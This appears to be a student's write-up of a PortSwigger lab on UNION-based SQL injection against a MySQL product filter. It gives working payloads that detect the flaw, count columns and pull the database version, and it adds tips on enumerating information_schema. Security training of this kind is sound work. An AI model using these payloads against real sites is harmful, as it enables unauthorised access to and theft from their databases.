## Lab Goal

Retrieve the **database version string** using a **UNION-based SQL Injection**.

---

# Vulnerability

The application filters products using the `category` parameter.

Example request:

```http
GET /filter?category=Pets
```

The backend query is likely similar to:

```sql
SELECT name, description
FROM products
WHERE category='Pets';
```

The `category` parameter is inserted directly into the SQL query without proper sanitization.

---

# Discovery

Appending a single quote (`'`) caused:

```http
GET /filter?category=Pets'
```

Response:

```
500 Internal Server Error
```

This indicates that the application is vulnerable to SQL Injection.

---

# Finding the Number of Columns

The first attempt used the standard SQL comment syntax:

```sql
' ORDER BY 1--
```

Response:

```
500 Internal Server Error
```

Since this lab runs on **MySQL**, the comment syntax used by the application is:

```sql
#
```

Testing again:

```sql
' ORDER BY 1#
```

Response:

```
200 OK
```

Next:

```sql
' ORDER BY 3#
```

Response:

```
500 Internal Server Error
```

This indicates that the original query returns **2 columns**.

---

# Confirming UNION Injection

Test:

```sql
' UNION SELECT NULL,NULL#
```

Response:

```
200 OK
```

This confirms:

- UNION injection works.
- The query has two columns.
- The injected query matches the original query structure.

---

# Retrieving the Database Version

MySQL provides the database version through the function:

```sql
version()
```

Payload:

```sql
' UNION SELECT 'test',version()#
```

Request:

```http
GET /filter?category=Pets' UNION SELECT 'test',version()#
```

Response:

```
test

8.0.42-0ubuntu0.20.04.1
```

The version string is displayed, solving the lab.

---

# Final SQL Query

Original query:

```sql
SELECT name, description
FROM products
WHERE category='Pets';
```

After injection:

```sql
SELECT name, description
FROM products
WHERE category='Pets'

UNION

SELECT 'test', version();
```

The UNION combines the application query with the injected query, allowing the database version to be displayed.

---

# Why It Works

The injected query returns two values:

```sql
'test'

version()
```

The application displays the returned values because:

- The number of columns matches.
- The data types are compatible.
- One of the returned columns is reflected in the page.

---

# MySQL Comment Syntax

Unlike many databases, MySQL supports multiple comment styles:

```sql
#
```

```sql
-- 
```

```sql
/* ... */
```

> **Important:** `--` in MySQL must be followed by a **space**. In this lab, using `#` successfully commented out the remainder of the original query.

---

# Key Learning Points

- A single quote (`'`) causing an SQL error is a strong SQL Injection indicator.
- `ORDER BY` helps determine the number of columns returned by the original query.
- `UNION SELECT NULL,NULL` confirms UNION compatibility.
- `version()` is a MySQL function that returns the database version.
- Different DBMSs support different comment syntaxes.

---

# Bug Bounty Tips

After identifying MySQL:

Useful functions include:

```sql
version()

database()

user()
```

Common system tables:

```sql
information_schema.tables

information_schema.columns
```

Always identify the DBMS before attempting enumeration, as SQL syntax varies between databases.

---

# Payloads Used

Detect SQL Injection:

```sql
'
```

Find the number of columns:

```sql
' ORDER BY 1#
```

```sql
' ORDER BY 3#
```

Confirm UNION injection:

```sql
' UNION SELECT NULL,NULL#
```

Retrieve database version:

```sql
' UNION SELECT 'test',version()#
```

---

# PortSwigger Lab

**Topic:** Database Enumeration

**Technique:** UNION-Based SQL Injection

**Database:** MySQL

**Lab:** SQL injection attack, querying the database type and version on MySQL and Microsoft